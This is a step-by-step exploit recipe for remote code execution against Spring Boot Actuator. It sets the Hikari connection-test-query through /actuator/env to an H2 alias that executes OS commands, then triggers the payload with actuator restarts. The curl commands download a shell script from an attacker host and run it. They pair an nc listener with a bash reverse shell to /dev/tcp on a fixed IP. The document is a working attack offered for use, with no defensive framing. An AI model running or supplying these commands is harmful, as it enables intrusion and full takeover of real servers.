# Springboot-Actuator-RCE

    curl -X 'POST' -H 'Content-Type: application/json' -H 'x-9ad42dea0356cb04: 172.16.0.21' --data-binary $'{\"name\":\"spring.datasource.hikari.connection-test-query\",\"value\":\"CREATE ALIAS EXEC AS CONCAT(\'String shellexec(String cmd) throws java.io.IOException { java.util.Scanner s = new\',\' java.util.Scanner(Runtime.getRun\',\'time().exec(cmd).getInputStream()); if (s.hasNext()) {return s.next();} throw new IllegalArgumentException(); }\');CALL EXEC(\'wget http://attacker-ip/shell.sh -O /tmp/shell.sh\');\"}' "https://victim-server/actuator/env" -k


2. curl -X POST https://victim-server/actuator/restart/

curl -X 'POST' -H 'Content-Type: application/json' -H 'x-9ad42dea0356cb04: 172.16.0.21' --data-binary $'{\"name\":\"spring.datasource.hikari.connection-test-query\",\"value\":\"CREATE ALIAS EXEC AS CONCAT(\'String shellexec(String cmd) throws java.io.IOException { java.util.Scanner s = new\',\' java.util.Scanner(Runtime.getRun\',\'time().exec(cmd).getInputStream()); if (s.hasNext()) {return s.next();} throw new IllegalArgumentException(); }\');CALL EXEC(\'bash /tmp/shell.sh\');\"}' "https://victim-server/actuator/env" -k


3. on attacker server: nc -lvp <port-in-the-shell.sh>

4. curl -X POST https://victim-server/actuator/restart/




shell.sh content: 
#!/bin/bash

bash -i >& /dev/tcp/10.9.201.135/9999 0>&1
